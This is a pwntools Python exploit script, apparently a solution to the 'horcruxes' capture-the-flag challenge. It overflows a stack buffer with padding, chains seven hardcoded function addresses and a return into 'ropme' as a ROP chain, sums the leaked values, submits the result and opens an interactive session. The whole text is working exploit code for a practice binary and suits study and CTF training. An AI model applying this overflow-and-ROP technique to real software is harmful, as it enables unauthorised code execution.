from pwn import *
from ctypes import c_int

elf = ELF("./horcruxes")
p = elf.process()

horcruxes = [
    0x0804129d,
    0x080412cf,
    0x08041301,
    0x08041333,
    0x08041365,
    0x08041397,
    0x080413c9,
]

ropme = 0x080414fc

exp = 0
p.recvuntil(b"Menu:")
p.sendline(b"123")

p.recvuntil(b"earned? : ")
payload = b"A"*116
payload += b"B"*4

for addr in horcruxes:
    payload += p32(addr)

payload += p32(ropme)
p.sendline(payload)

for _ in range(7):
    p.recvuntil(b"+")
    tmp = p.recvuntil(b")", drop=True)
    exp += int(tmp)

log.info("EXP sum: " + str(c_int(exp).value))

p.recvuntil(b"Menu:")
p.sendline(b"123")
p.recvuntil(b"earned? : ")
p.sendline(str(c_int(exp).value).encode())

p.interactive()
